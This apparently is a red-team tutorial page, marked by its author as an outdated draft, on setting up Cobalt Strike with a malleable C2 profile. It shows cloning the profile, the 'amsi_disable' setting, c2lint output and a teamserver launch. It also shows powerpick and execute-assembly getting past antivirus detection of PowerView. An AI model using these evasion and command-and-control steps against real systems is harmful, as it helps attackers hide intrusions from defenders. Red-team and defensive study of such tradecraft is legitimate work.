# C2 Profiles

This is a WIP/draft and also outdated. The latest version of Cobalt Strike is 4.8 and I wrote this for 4.2 a few years back. I plan to redo this - stay tuned.

# Threatexpress C2

If an actor or red team operator wants to blend in, using a malleable C2 profile is how they will get the job done. To obtain a Malleable profile, you need to find one you think will work for you.

After you locate your preferred one, we clone it to your system.

```
┌──(kali㉿kali)-[/opt/cobaltstrike/Profiles]       
└─$ git clone https://github.com/threatexpress/malleable-c2.git                                        
Cloning into 'malleable-c2'...                                                                         
remote: Enumerating objects: 103, done.                                                                
remote: Counting objects: 100% (30/30), done.                                                          
remote: Compressing objects: 100% (24/24), done.
remote: Total 103 (delta 18), reused 14 (delta 6), pack-reused 73                                      
Receiving objects: 100% (103/103), 79.71 KiB | 2.75 MiB/s, done.                                       
Resolving deltas: 100% (56/56), done.
```

Since we are using Cobalt Strike 4.2, we need to use the below profile.

```
┌──(kali㉿kali)-[/opt/cobaltstrike/Profiles/threatexpress_malleable-c2]                                                                                                                              
└─$ cat jquery-c2.4.3.profile
# Malleable C2 Profile                                                                                                                                                                                         
# Version: CobaltStrike 4.3
```

A good profile will contain this line somewhere in the profile.

```
set amsi_disable "true";
```

The **amsi\_disable** option directs powerpick, execute-assembly, and psinject to patch the **AmsiScanBuffer** function before loading .NET or PowerShell code. This limits the Antimalware Scan Interface visibility into these capabilities.

Note: Whenever you modify a C2 profile, always run c2lint against it to ensure it doesn't have any breaking bugs. It will also point out any obvious OPSEC considerations.

```
┌──(kali㉿kali)-[/opt/cobaltstrike]                                                                                                                                                                            
└─$ ./c2lint /opt/cobaltstrike/Profiles/threatexpress_malleable-c2/jquery-c2.4.3.profile

<snipped>

[+] POST 3x check passed
[+] .http-get.server.output size is good
[+] .http-get.client size is good
[+] .http-post.client size is good
[+] .http-get.client.metadata transform+mangle+recover passed (1 byte[s])
[+] .http-get.client.metadata transform+mangle+recover passed (100 byte[s])
[+] .http-get.client.metadata transform+mangle+recover passed (128 byte[s])
[+] .http-get.client.metadata transform+mangle+recover passed (256 byte[s])
[+] .http-get.server.output transform+mangle+recover passed (0 byte[s])
[+] .http-get.server.output transform+mangle+recover passed (1 byte[s])
[+] .http-get.server.output transform+mangle+recover passed (48248 byte[s])
[+] .http-get.server.output transform+mangle+recover passed (1048576 byte[s])
[+] .http-post.client.id transform+mangle+recover passed (4 byte[s])
[+] .http-post.client.output transform+mangle+recover passed (0 byte[s])
[+] .http-post.client.output transform+mangle+recover passed (1 byte[s])
[+] .http-post.client.output POSTs results
[+] .http-post.client.output transform+mangle+recover passed (48248 byte[s])
[+] .http-post.client.output transform+mangle+recover passed (1048576 byte[s])
[+] Beacon profile specifies an HTTP Cookie header. Will tell WinINet to allow this.
[%] [OPSEC] .host_stage is true. Your Beacon payload is available to anyone that connects to your server to request it. Are you OK with this? 
[!] .code-signer.keystore is missing. Will not sign executables and DLLs
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
[+] SSL certificate generation OK
```

Next we start our teamserver with our very secure password.

```
┌──(kali㉿kali)-[/opt/cobaltstrike]
└─$ sudo ./teamserver 172.16.43.2 h4ck3d! /opt/cobaltstrike/Profiles/threatexpress_malleable-c2/jquery-c2.4.3.profile                                                                                    [sudo] password for kali: 
[*] Will use existing X509 certificate and keystore (for SSL)
[+] I see you're into threat replication. /opt/cobaltstrike/Profiles/threatexpress_malleable-c2/jquery-c2.4.2.profile loaded.
[!] Woah! Your profile disables hosted payload stages. Payload staging won't work.
[+] Team server is up on 0.0.0.0:50050
[*] SHA256 hash of SSL cert is: 8b68ececb7f17254511469d2890e77b021f12cc8746b2ded1c9238f271babf20
[+] Listener: http-vpn started!
[+] Listener: http-vpn1 started!
[+] Listener: msf-shell-inject started!
```

This should allow us to auto-bypass AMSI.

If we try to execute PowerView using **powershell**, we are detected by AV.

![](631f2f7e9b1a5e40bb0179bd4614027b8717b55484c05fa30ff49e9d8ed8189b)

Although, if we use **powerpick**, the Malleable profile we are using auto-bypasses/patches AMSI.

![](3eeee593cadb6b04b9c7aceaff43d90e0b61ae70aa341c5190bd2bcc8e7401d8)

Same thing for **execute-assembly**.

![](8e08b39d01db27e48f3be91823abdab98be4f253b6550b46a7cd686244144f60)